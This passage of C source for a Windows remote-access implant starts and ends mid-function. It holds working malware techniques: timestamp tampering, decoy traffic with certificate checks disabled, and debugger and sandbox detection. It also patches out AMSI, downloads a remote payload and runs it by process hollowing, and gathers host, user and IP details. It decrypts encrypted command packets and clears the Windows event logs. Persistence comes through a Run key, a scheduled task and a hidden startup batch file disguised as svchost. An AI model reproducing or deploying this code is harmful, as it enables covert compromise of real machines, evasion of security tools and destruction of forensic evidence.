    if (depth > 10) return;  // Reasonable limit

    printf("[*] Obfuscating file timestamps in: %s (depth: %d)\n", basePath, depth);
    fflush(stdout);
    
    if (!basePath || strlen(basePath) == 0) {
        printf("[-] Invalid path\n");
        return;
    }
    
    char searchPath[MAX_PATH];
    snprintf(searchPath, sizeof(searchPath), "%s\\\\*", basePath);
    
    WIN32_FIND_DATAA ffd;
    HANDLE hFind = FindFirstFileA(searchPath, &ffd);
    
    if (hFind == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot access directory: %s\n", basePath);
        return;
    }
    
    do {
        if (strcmp(ffd.cFileName, ".") == 0 || strcmp(ffd.cFileName, "..") == 0) 
            continue;
        
        char filepath[MAX_PATH];
        snprintf(filepath, sizeof(filepath), "%s\\\\%s", basePath, ffd.cFileName);
        
        if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            obfuscateFileTimestamps(filepath, depth + 1);  // Incrementar profundidad
        } else {
            if (isSensitiveFile(ffd.cFileName)) {
                HANDLE hFile = CreateFileA_Unhooked(filepath,
                    FILE_WRITE_ATTRIBUTES,
                    FILE_SHARE_READ | FILE_SHARE_WRITE,
                    NULL,
                    OPEN_EXISTING,
                    FILE_ATTRIBUTE_NORMAL,
                    NULL);
                
                if (hFile != INVALID_HANDLE_VALUE) {
                    FILETIME ftNow;
                    GetSystemTimeAsFileTime(&ftNow);
                    
                    if (SetFileTime(hFile, NULL, &ftNow, &ftNow)) {
                        printf("[+] Timestamps obfuscated: %s\n", filepath);
                    } else {
                        printf("[-] Failed to obfuscate: %s (Error: %lu)\n", filepath, GetLastError());
                    }
                    
                    CloseHandle(hFile);
                } else {
                    printf("[-] Failed to open file: %s (Error: %lu)\n", filepath, GetLastError());
                }
            }
        }
    } while (FindNextFileA(hFind, &ffd) != 0);
    
    FindClose(hFind);
}

// traffic.c
void simulateLegitimateTraffic(void* param) {
    printf("[*] Starting legitimate traffic simulation...\n");
    fflush(stdout);

    while (1) {
        int ua_idx = rand() % NUM_USER_AGENTS;
        int url_idx = rand() % NUM_URLS;

        const char* url = TRAFFIC_URLS[url_idx];
        const char* ua = TRAFFIC_UAS[ua_idx];

        // Parse URL
        char host[256] = {0};
        char path[512] = "/";
        const char* host_start = strstr(url, "://") ? strstr(url, "://") + 3 : url;
        const char* path_start = strchr(host_start, '/');
        if (path_start) {
            strncpy(host, host_start, path_start - host_start);
            strcpy(path, path_start);
        } else {
            strcpy(host, host_start);
        }

        HINTERNET hSession = WinHttpOpen(
            UTF8ToWide(ua),
            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
            WINHTTP_NO_PROXY_NAME,
            WINHTTP_NO_PROXY_BYPASS,
            0
        );
        if (!hSession) {
            Sleep(30000 + rand() % 60000);
            continue;
        }

        HINTERNET hConnect = WinHttpConnect(hSession, UTF8ToWide(host), 443, 0);
        if (!hConnect) {
            WinHttpCloseHandle(hSession);
            Sleep(30000 + rand() % 60000);
            continue;
        }

        HINTERNET hRequest = WinHttpOpenRequest(
            hConnect,
            L"GET",
            UTF8ToWide(path),
            NULL,
            WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES,
            WINHTTP_FLAG_SECURE
        );
        if (!hRequest) {
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(30000 + rand() % 60000);
            continue;
        }

        // Ignorar errores de certificado
        DWORD flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_UNKNOWN_CA;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));

        if (WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
            WinHttpReceiveResponse(hRequest, NULL);
            DWORD bytesRead;
            char buffer[4096];
            while (WinHttpReadData(hRequest, buffer, sizeof(buffer) - 1, &bytesRead) && bytesRead > 0);
        }

        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);

        Sleep(30000 + rand() % 60000); // 30-90 segundos
    }
}

void restartClient() {
    printf("[*] Restarting client...\n");
    fflush(stdout);
    // Obtener la ruta del ejecutable actual
    char executable[MAX_PATH];
    if (!GetModuleFileNameA(NULL, executable, MAX_PATH)) {
        printf("[-] Failed to get executable path.\n");
        return;
    }

    // Crear un nuevo proceso con el mismo ejecutable
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);

    char cmdLine[MAX_PATH];
    snprintf(cmdLine, sizeof(cmdLine), "\\"%s\\"", executable);

    if (CreateProcessA(
        executable,
        cmdLine,
        NULL,
        NULL,
        FALSE,
        0,
        NULL,
        NULL,
        &si,
        &pi
    )) {
        // Cerrar handles
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        printf("[+] New instance started.\n");
    } else {
        printf("[-] Failed to start new instance: %lu\n", GetLastError());
    }

    // Terminar el proceso actual
    ExitProcess(0);
}
BOOL checkDebuggers() {
    printf("[*] Checking for debuggers...\n");
    fflush(stdout);

    // 1. IsDebuggerPresent (basic API)
    if (IsDebuggerPresent()) {
        printf("[+] Debugger detected: IsDebuggerPresent()\n");
        return TRUE;
    }

    // 2. Lista de procesos sospechosos (en WCHAR*)
    const WCHAR* debuggers[] = {
        L"ollydbg.exe",
        L"x64dbg.exe",
        L"x32dbg.exe",
        L"ida.exe",
        L"ida64.exe",
        L"ImmunityDebugger.exe",
        L"windbg.exe",
        L"procmon.exe",
        L"procexp.exe",
        L"tcpview.exe",
        L"autoruns.exe",
        L"sysmon.exe",
        L"fiddler.exe",
        L"wireshark.exe",
        L"processhacker.exe"
    };
    const int num_debuggers = 15;

    // Tomar snapshot de procesos
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create process snapshot.\n");
        return FALSE;
    }

    PROCESSENTRY32W pe32 = {0};
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    if (!Process32FirstW(hSnapshot, &pe32)) {
        printf("[-] Process32First failed.\n");
        CloseHandle(hSnapshot);
        return FALSE;
    }

    do {
        // Convert to lowercase and compare with _wcsicmp
        for (int i = 0; i < num_debuggers; i++) {
            if (_wcsicmp(pe32.szExeFile, debuggers[i]) == 0) {
                printf("[+] Debugger process detected: %ls (PID: %lu)\n", pe32.szExeFile, pe32.th32ProcessID);
                CloseHandle(hSnapshot);
                return TRUE;
            }
        }
    } while (Process32NextW(hSnapshot, &pe32));

    CloseHandle(hSnapshot);
    printf("[-] No debuggers detected.\n");
    return FALSE;
}

unsigned char* MapPEToMemory(unsigned char* rawPE, DWORD rawSize, DWORD* mappedSize) {
    printf("[*] MapPetomemory...\n");
    fflush(stdout);
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)rawPE;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(rawPE + dos->e_lfanew);

    *mappedSize = nt->OptionalHeader.SizeOfImage;
    unsigned char* image = (unsigned char*)VirtualAlloc(NULL, *mappedSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!image) return NULL;

    // Copiar cabeceras
    memcpy(image, rawPE, nt->OptionalHeader.SizeOfHeaders);

    // Copiar secciones
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (section[i].PointerToRawData == 0 || section[i].SizeOfRawData == 0) continue;
        memcpy(image + section[i].VirtualAddress, rawPE + section[i].PointerToRawData, section[i].SizeOfRawData);
    }

    return image;
}

BOOL downloadAndExecute(const char* url, const char* targetProcess) {
    printf("[*] downloadAndExecute: downloading PE from %s\n", url);

    // Descargar el payload
    DWORD payloadSize = 0;
    BYTE* payload = DownloadToBuffer(url, &payloadSize);
    if (!payload || payloadSize == 0) {
        printf("[-] Failed to download payload\n");
        return FALSE;
    }

    // Validate it is 64-bit (as you had it)
    if (!is_64bit(payload)) {
        printf("[-] Only 64-bit PE supported\n");
        free(payload);
        return FALSE;
    }

    // === Save to disk with a clean name ===
    const char* filename = "hellbird.exe";  // Nombre fijo, o extraer de URL

    printf("[*] Saving downloaded payload to: %s\n", filename);

    HANDLE hFile = CreateFileA_Unhooked(filename, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot create file: %s (Error: %lu)\n", filename, GetLastError());
        free(payload);
        return FALSE;
    }

    DWORD written = 0;
    if (!WriteFile(hFile, payload, payloadSize, &written, NULL) || written != payloadSize) {
        printf("[-] Failed to write payload to disk\n");
        CloseHandle(hFile);
        DeleteFileA(filename);
        free(payload);
        return FALSE;
    }

    CloseHandle(hFile);
    free(payload);

    printf("[+] Payload saved to: %s\n", filename);

    // === Ahora llama a overWrite con el archivo local ===
    overWrite(targetProcess, filename);

    return TRUE;
}

BOOL DecryptPacket(BYTE* buffer, DWORD* buffer_len) {
    printf("[D] DecryptPacket (CFB 128-bit): buffer_len = %lu\n", *buffer_len);
    fflush(stdout);
    
    if (*buffer_len < 16) {
        printf("[-] buffer too small\n");
        fflush(stdout);
        return FALSE;
    }
    
    // Extraer IV y ciphertext
    BYTE iv[16];
    memcpy(iv, buffer, 16);
    BYTE* ciphertext = buffer + 16;
    DWORD ciphertext_len = *buffer_len - 16;
    
    // DEBUG: Show extracted IV and ciphertext
    printf("[D] Extracted IV: ");
    for (int i = 0; i < 16; i++) printf("%02x ", iv[i]);
    printf("\n[D] Ciphertext (%lu bytes): ", ciphertext_len);
    for (DWORD i = 0; i < ciphertext_len; i++) printf("%02x ", ciphertext[i]);
    printf("\n");
    
    if (ciphertext_len == 0) {
        *buffer_len = 0;
        return TRUE;
    }
    
    // Buffer temporal para plaintext
    BYTE* plaintext = (BYTE*)malloc(ciphertext_len);
    if (!plaintext) {
        printf("[-] malloc failed for plaintext\n");
        fflush(stdout);
        return FALSE;
    }
    
    // Inicializar contexto AES
    struct AES_ctx ctx;
    AES_init_ctx(&ctx, aes_key);
    
    // CFB 128-bit: procesar en bloques de hasta 16 bytes
    BYTE feedback_register[16];
    memcpy(feedback_register, iv, 16);
    
    DWORD processed = 0;
    while (processed < ciphertext_len) {
        // Cifrar el feedback register para obtener keystream
        BYTE keystream[16];
        memcpy(keystream, feedback_register, 16);
        AES_ECB_encrypt(&ctx, keystream);
        
        // Procesar hasta 16 bytes o lo que quede
        DWORD block_size = (ciphertext_len - processed < 16) ? (ciphertext_len - processed) : 16;
        
        printf("[D] CFB Block at %lu (size=%lu):\n", processed, block_size);
        printf("    Feedback: ");
        for (int i = 0; i < 16; i++) printf("%02x ", feedback_register[i]);
        printf("\n    Keystream: ");
        for (int i = 0; i < (int)block_size; i++) printf("%02x ", keystream[i]);
        printf("\n");
        
        // XOR ciphertext con keystream
        for (DWORD i = 0; i < block_size; i++) {
            plaintext[processed + i] = ciphertext[processed + i] ^ keystream[i];
        }
        
        // Update feedback register for next iteration
        if (processed + 16 < ciphertext_len) {
            // More blocks remain: feedback = current ciphertext
            memcpy(feedback_register, &ciphertext[processed], 16);
        }
        
        processed += block_size;
    }
    
    // Copiar resultado al buffer original
    memcpy(buffer, plaintext, ciphertext_len);
    free(plaintext);
    *buffer_len = ciphertext_len;
    
    // Output final
    printf("[D] Plaintext (hex): ");
    for (DWORD i = 0; i < *buffer_len; i++) {
        printf("%02x ", buffer[i]);
    }
    printf("\n[D] Plaintext (str): '");
    for (DWORD i = 0; i < *buffer_len; i++) {
        unsigned char c = buffer[i];
        printf("%c", (c >= 32 && c <= 126) ? c : '.');
    }
    printf("'\n");
    fflush(stdout);
    
    return TRUE;
}

char* GetIPs() {
    printf("[*] getips...\n");
    fflush(stdout);
    char* ips = malloc(1024);
    if (!ips) return NULL; // Verificar malloc
    
    ips[0] = '\0';
    PIP_ADAPTER_INFO adapterInfo = NULL;
    PIP_ADAPTER_INFO adapter = NULL;
    ULONG len = 0;

    GetAdaptersInfo(adapterInfo, &len);
    adapterInfo = (IP_ADAPTER_INFO*)malloc(len);
    if (!adapterInfo) {
        free(ips); // Free if it fails
        return NULL;
    }
    
    if (GetAdaptersInfo(adapterInfo, &len) == NO_ERROR) {
        adapter = adapterInfo;
        while (adapter) {
            if (adapter->Type == MIB_IF_TYPE_ETHERNET || adapter->Type == IF_TYPE_PPP) {
                strcat(ips, adapter->IpAddressList.IpAddress.String);
                if (adapter->Next) strcat(ips, ", ");
            }
            adapter = adapter->Next;
        }
    }
    
    free(adapterInfo);
    return ips; // El que llama debe hacer free(ips)
}


char* GetHostname() {
    printf("[*] gethostname...\n");
    fflush(stdout);
    
    char* hostname = malloc(256);
    if (!hostname) return NULL; // Verificar malloc
    
    DWORD size = 256;
    if (!GetComputerNameA(hostname, &size)) {
        free(hostname); // Free if GetComputerNameA fails
        return NULL;
    }
    
    return hostname; // El que llama debe hacer free(hostname)
}

char* GetUsername() {
    printf("[*] getusername...\n");
    fflush(stdout);
    
    char* username = malloc(256);
    if (!username) return NULL; // Verificar malloc
    
    DWORD size = 256;
    if (!GetUserNameA(username, &size)) {
        free(username); // Free if GetUserNameA fails
        return NULL;
    }
    
    return username; // El que llama debe hacer free(username)
}


BOOL patchAMSI(void) {
    printf("[*] amsi...\n");
    fflush(stdout);
    HMODULE amsi_dll = LoadLibraryA("amsi.dll");
    if (amsi_dll == NULL) return FALSE;
    FARPROC scan_buffer_addr = GetProcAddress(amsi_dll, "AmsiScanBuffer");
    if (scan_buffer_addr == NULL) { FreeLibrary(amsi_dll); return FALSE; }
    DWORD old_protect;
    if (!VirtualProtect((LPVOID)scan_buffer_addr, 1, PAGE_EXECUTE_READWRITE, &old_protect)) { FreeLibrary(amsi_dll); return FALSE; }
    char patch[] = { 0xC3 };
    WriteProcessMemory_Unhooked(GetCurrentProcess(), (LPVOID)scan_buffer_addr, patch, sizeof(patch), NULL);
    VirtualProtect((LPVOID)scan_buffer_addr, 1, old_protect, &old_protect);
    FreeLibrary(amsi_dll);
    return TRUE;
}
// ====================================================================
// PE HELPERS (usando winnt.h)
// ====================================================================
PIMAGE_NT_HEADERS get_nt_headers(BYTE* buffer) {
    if (!buffer) return NULL;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)buffer;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        return NULL;
    }
    return (PIMAGE_NT_HEADERS)(buffer + dos->e_lfanew);  // ← sin *
}

BOOL is_64bit(BYTE* buffer) {
    PIMAGE_NT_HEADERS nt = get_nt_headers(buffer);
    if (!nt) return FALSE;
    return nt->OptionalHeader.Magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC;
}

DWORD get_image_size(BYTE* buffer) {
    PIMAGE_NT_HEADERS nt = get_nt_headers(buffer);
    if (!nt) return 0;
    return nt->OptionalHeader.SizeOfImage;
}

DWORD get_entry_point_rva(BYTE* buffer) {
    PIMAGE_NT_HEADERS nt = get_nt_headers(buffer);
    return nt ? nt->OptionalHeader.AddressOfEntryPoint : 0;
}


BYTE* pe_buffer_to_virtual_image(BYTE* raw_buffer, DWORD* out_size) {
    PIMAGE_NT_HEADERS nt = get_nt_headers(raw_buffer);
    if (!nt) return NULL;

    DWORD image_size = nt->OptionalHeader.SizeOfImage;
    BYTE* virtual_image = (BYTE*)VirtualAlloc(NULL, image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!virtual_image) {
        printf("[-] VirtualAlloc failed: %lu\n", GetLastError());
        return NULL;
    }

    memcpy(virtual_image, raw_buffer, nt->OptionalHeader.SizeOfHeaders);

    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD raw = section[i].PointerToRawData;
        DWORD size = section[i].SizeOfRawData;
        DWORD va = section[i].VirtualAddress;
        if (raw && size) {
            memcpy(virtual_image + va, raw_buffer + raw, size);
        }
    }

    *out_size = image_size;
    return virtual_image;
}
// ====================================================================
// PROCESS MANIPULATION
// ====================================================================

BOOL create_suspended_process(char* path, PROCESS_INFORMATION* pi) {
    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    return CreateProcessA(path, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, pi);
}


ULONGLONG get_remote_image_base(PROCESS_INFORMATION* pi, BOOL is_32bit_target) {
    ULONGLONG peb_addr = 0;
    SIZE_T read = 0;

    // === 1. Intentar con GetThreadContext ===
#ifdef _WIN64
    if (is_32bit_target) {
        WOW64_CONTEXT ctx = {0};
        ctx.ContextFlags = CONTEXT_INTEGER;
        if (Wow64GetThreadContext(pi->hThread, &ctx)) {
            peb_addr = ctx.Ebx;
        }
    } else {
#endif
        CONTEXT ctx = {0};
        ctx.ContextFlags = CONTEXT_INTEGER;
        if (GetThreadContext(pi->hThread, &ctx)) {
#ifdef _WIN64
            peb_addr = ctx.Rdx;
#else
            peb_addr = ctx.Ebx;
#endif
        }
#ifdef _WIN64
    }
#endif

    // Validar y leer ImageBase desde PEB
    if (peb_addr != 0) {
        ULONGLONG image_base = 0;
        ULONGLONG peb_offset = is_32bit_target ? 0x8 : 0x10;  // Offset del ImageBase en el PEB
        if (ReadProcessMemory(pi->hProcess, (LPCVOID)(peb_addr + peb_offset), &image_base, sizeof(ULONGLONG), &read)) {
            if (image_base != 0) {
                printf("[+] Remote image base from PEB (context): 0x%llX\n", image_base);
                return image_base;
            }
        }
    }

    // === 2. Fallback: NtQueryInformationProcess ===
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) {
        printf("[-] Failed to get ntdll handle\n");
        return 0;
    }

    typedef NTSTATUS (WINAPI* NtQueryInformationProcess_t)(
        HANDLE ProcessHandle,
        ULONG ProcessInformationClass,
        PVOID ProcessInformation,
        ULONG ProcessInformationLength,
        PULONG ReturnLength
    );

    NtQueryInformationProcess_t NtQueryInformationProcess = 
        (NtQueryInformationProcess_t)GetProcAddress(ntdll, "NtQueryInformationProcess");

    if (!NtQueryInformationProcess) {
        printf("[-] Failed to get NtQueryInformationProcess\n");
        return 0;
    }

    PROCESS_BASIC_INFORMATION pbi = {0};
    ULONG tmp = 0;
    NTSTATUS status = NtQueryInformationProcess(pi->hProcess, 0, &pbi, sizeof(pbi), &tmp);
    if (!NT_SUCCESS(status)) {
        printf("[-] NtQueryInformationProcess failed: 0x%08X\n", status);
        return 0;
    }

    if (!pbi.PebBaseAddress) {
        printf("[-] PEB Base Address is NULL\n");
        return 0;
    }

    // Leer ImageBaseAddress desde el PEB remoto
    // Offset: 0x10 en x64, 0x8 en x86
    ULONGLONG remote_image_base = 0;
    ULONGLONG peb_image_base_offset = is_32bit_target ? 0x8 : 0x10;

    if (!ReadProcessMemory(pi->hProcess, (PCHAR)pbi.PebBaseAddress + peb_image_base_offset, &remote_image_base, sizeof(remote_image_base), &read)) {
        printf("[-] Failed to read ImageBase from remote PEB\n");
        return 0;
    }

    if (remote_image_base == 0) {
        printf("[-] Remote ImageBase is 0\n");
        return 0;
    }

    printf("[+] Remote image base from NtQueryInformationProcess: 0x%llX\n", remote_image_base);
    return remote_image_base;
}

BOOL update_remote_entry_point(PROCESS_INFORMATION* pi, ULONGLONG entry_point_va, BOOL is_32bit) {
#ifdef _WIN64
    if (is_32bit) {
        WOW64_CONTEXT ctx = { 0 };
        ctx.ContextFlags = CONTEXT_INTEGER;
        if (!Wow64GetThreadContext(pi->hThread, &ctx)) return FALSE;
        ctx.Eax = (DWORD)entry_point_va;
        return Wow64SetThreadContext(pi->hThread, &ctx);
    } else {
        CONTEXT ctx = { 0 };
        ctx.ContextFlags = CONTEXT_INTEGER;
        if (!GetThreadContext(pi->hThread, &ctx)) return FALSE;
        ctx.Rcx = entry_point_va;
        return SetThreadContext(pi->hThread, &ctx);
    }
#else
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_INTEGER;
    if (!GetThreadContext(pi->hThread, &ctx)) return FALSE;
    ctx.Eax = (DWORD)entry_point_va;
    return SetThreadContext(pi->hThread, &ctx);
#endif
}

// ====================================================================
// MAIN FUNCTION: overWrite
// ====================================================================
void overWrite(const char* targetPath, const char* payloadPath) {
    printf("[*] Starting migration to: %s\n", targetPath);
   // Verificar si payloadPath es una URL
    if (strncmp(payloadPath, "http", 4) == 0) {
        DWORD fileSize = 0;
        unsigned char* downloaded = DownloadToBuffer(payloadPath, &fileSize);
        if (!downloaded) {
            printf("[-] Failed to download payload\n");
            return;
        }
        
        // Guardar temporalmente
        char tempPath[MAX_PATH];
        GetTempPathA(MAX_PATH, tempPath);
        strcat(tempPath, "temp_payload.exe");
        
        FILE* fp = fopen(tempPath, "wb");
        if (fp) {
            fwrite(downloaded, 1, fileSize, fp);
            fclose(fp);
            free(downloaded);
            
            // Ahora usar el archivo descargado
            overWrite(targetPath, tempPath);
            DeleteFileA(tempPath);
            return;
        }
    }
    // === 1. Cargar payload ===
    HANDLE hFile = CreateFileA_Unhooked(payloadPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] Cannot open payload: %s\n", payloadPath);
        return;
    }

    DWORD rawSize = GetFileSize(hFile, NULL);
    BYTE* rawBuffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, rawSize);
    DWORD read = 0;
    ReadFile(hFile, rawBuffer, rawSize, &read, NULL);
    CloseHandle(hFile);

    if (read != rawSize) {
        printf("[-] Failed to read payload\n");
        HeapFree(GetProcessHeap(), 0, rawBuffer);
        return;
    }

    DWORD payloadImageSize = 0;
    BYTE* payloadImage = pe_buffer_to_virtual_image(rawBuffer, &payloadImageSize);
    HeapFree(GetProcessHeap(), 0, rawBuffer);

    if (!payloadImage) {
        printf("[-] Failed to map payload\n");
        return;
    }
    printf("[+] Payload mapped: %lu bytes\n", payloadImageSize);

    // === 2. Crear proceso suspendido ===
    PROCESS_INFORMATION pi = {0};
    if (!create_suspended_process((char*)targetPath, &pi)) {
        VirtualFree(payloadImage, 0, MEM_RELEASE);
        return;
    }
    printf("[+] Suspended process created: PID %lu\n", pi.dwProcessId);

    // === 3. Reservar 2 MB en el proceso remoto ===
    LPVOID remoteBuffer = VirtualAllocEx(pi.hProcess, NULL, 0x200000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteBuffer) {
        printf("[-] VirtualAllocEx failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        VirtualFree(payloadImage, 0, MEM_RELEASE);
        return;
    }
    printf("[+] Allocated 2 MB in remote process: %p\n", remoteBuffer);

    // === 4. Escribir payload completo ===
    SIZE_T written = 0;
    if (!WriteProcessMemory_Unhooked(pi.hProcess, remoteBuffer, payloadImage, payloadImageSize, &written)) {
        printf("[-] WriteProcessMemory_Unhooked failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        VirtualFree(payloadImage, 0, MEM_RELEASE);
        return;
    }
    printf("[+] Wrote %zu bytes to remote process\n", written);

    // === 5. Actualizar contexto del hilo para apuntar al nuevo entry point ===
    BOOL isPayload64 = is_64bit(payloadImage);
    ULONGLONG entryPointVA = (ULONGLONG)remoteBuffer + get_entry_point_rva(payloadImage);

    if (!update_remote_entry_point(&pi, entryPointVA, !isPayload64)) {
        printf("[-] Failed to update remote entry point\n");
        TerminateProcess(pi.hProcess, 1);
    } else {
        ResumeThread(pi.hThread);
        printf("[+] Migration successful. Process resumed.\n");
    }

    // === 6. Cleanup ===
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    VirtualFree(payloadImage, 0, MEM_RELEASE);
}
// Limpia el historial de comandos de la consola actual
void cleanSystemLogs() {
    printf("[*] Attempting to clean system logs and artifacts...\n");
    fflush(stdout);
    // 1. Limpiar historial de cmd.exe (doskey)
    system("doskey /reinstall");

    // 2. Borrar archivos temporales comunes
    system("del /f /q %TEMP%\\\beacon_temp_* 2>nul");
    system("del /f /q %TEMP%\\\*.tmp 2>nul");

    // 4. Limpiar el historial de comandos de la consola (cmd.exe)
    HANDLE hConOut = CreateFileA_Unhooked("CONOUT$", GENERIC_WRITE, FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hConOut != INVALID_HANDLE_VALUE) {
        DWORD written;
        WriteConsoleA(hConOut, "\x1b[2J\x1b[H", 7, &written, NULL); // ANSI clear screen
        CloseHandle(hConOut);
    }

    // 5. Intentar borrar eventos del registro (requiere SeSecurityPrivilege)
    // Nota: Esto generalmente requiere privilegios elevados y puede fallar.
    HANDLE hToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken)) {
        TOKEN_PRIVILEGES tp = {0};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        if (LookupPrivilegeValueA(NULL, "SeSecurityPrivilege", &tp.Privileges[0].Luid)) {
            AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
        }
        CloseHandle(hToken);
    }

    system("powershell -nop -c \\"Clear-EventLog -LogName Application,Security,System -ErrorAction SilentlyContinue\\"");

    printf("[+] System cleanup attempt completed.\n");
}

// ensurePersistence.c
BOOL ensurePersistence() {
    printf("[*] Setting up persistence...\n");
    fflush(stdout);

    char executable[MAX_PATH];
    if (!GetModuleFileNameA(NULL, executable, MAX_PATH)) {
        return FALSE;
    }

    // Method 1: Startup registry (HKCU) - Safe and common
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
        "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run",
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {

        if (RegSetValueExA(hKey, "SystemMaintenance", 0, REG_SZ,
                           (BYTE*)executable, strlen(executable) + 1) == ERROR_SUCCESS) {
            printf("[+] Added to registry Run key\n");
        } else {
            printf("[-] Failed to set registry value\n");
        }
        RegCloseKey(hKey);
    }

    // Method 2: Scheduled task as current user (no SYSTEM)
    char cmd[1024];
    snprintf(cmd, sizeof(cmd),
        "schtasks /create /tn \\"SystemMaintenanceTask\\" /tr \\"%s\\" /sc onlogon /rl HIGHEST /f >nul 2>&1",
        executable);

    int result = system(cmd);
    if (result == 0) {
        printf("[+] Scheduled task created (user context)\n");
    } else {
        printf("[-] Scheduled task creation failed (likely no permissions)\n");
    }

    // Method 3: Hidden file in Startup with legitimate name
    char startupPath[MAX_PATH];
    ExpandEnvironmentStringsA("%APPDATA%\\\\Microsoft\\\\Windows\\\\Start Menu\\\\Programs\\\\Startup\\\\svchost.bat",
                             startupPath, sizeof(startupPath));

    FILE* f = fopen(startupPath, "w");
    if (f) {
        // Uses hidden attributes and silent execution
        fprintf(f, "@echo off\nif not exist \\"%s\\" exit\n", executable);
        fprintf(f, "start \\"\\" /min \\"%s\\" >nul 2>&1\n", executable);
        fclose(f);

        // Hacer archivo oculto
        SetFileAttributesA(startupPath, FILE_ATTRIBUTE_HIDDEN);
        printf("[+] Added hidden batch to startup folder\n");
    } else {
        printf("[-] Failed to write startup batch\n");
    }

    return TRUE;
}


// isSandboxEnvironment.c
BOOL isSandboxEnvironment() {
    printf("[*] issandobox...\n");
    fflush(stdout);
    // 1. Number of CPUs
    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors <= 1) {
        return TRUE;
    }

    // 2. Memoria RAM < 6 GB
    MEMORYSTATUSEX memInfo;
    memInfo.dwLength = sizeof(memInfo);
    if (GlobalMemoryStatusEx(&memInfo)) {
        if (memInfo.ullTotalPhys < 6ULL * 1024 * 1024 * 1024) {
            return TRUE;
        }
    }

    // 3. MAC Address de VM
    PIP_ADAPTER_INFO adapterInfo = NULL;
    PIP_ADAPTER_INFO adapter = NULL;
    ULONG len = 0;
    GetAdaptersInfo(adapterInfo, &len);
    adapterInfo = (IP_ADAPTER_INFO*)malloc(len);
    if (GetAdaptersInfo(adapterInfo, &len) == NO_ERROR) {
        adapter = adapterInfo;
        while (adapter) {
            char mac_str[18];
            snprintf(mac_str, sizeof(mac_str), "%02X:%02X:%02X",
                adapter->Address[0], adapter->Address[1], adapter->Address[2]);

            if (strcmp(mac_str, "00:05:69") == 0 || // VMware
                strcmp(mac_str, "00:0C:29") == 0 || // VMware
                strcmp(mac_str, "00:50:56") == 0 || // VMware
                strcmp(mac_str, "08:00:27") == 0 || // VirtualBox
                strcmp(mac_str, "52:54:00") == 0) { // QEMU/KVM
                free(adapterInfo);
                return TRUE;
            }
            adapter = adapter->Next;
        }
    }
    if (adapterInfo) free(adapterInfo);

    // 4. Dispositivos de disco virtual
    if (GetDriveTypeA("C:\\\\") == DRIVE_FIXED) {
        HANDLE h = CreateFileA_Unhooked("\\\\\\\\.\\\\PhysicalDrive0", 0, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            STORAGE_PROPERTY_QUERY query = { StorageDeviceProperty };
            STORAGE_DEVICE_DESCRIPTOR descriptor;
            DWORD size;
            if (DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY, &query, sizeof(query), &descriptor, sizeof(descriptor), &size, NULL)) {
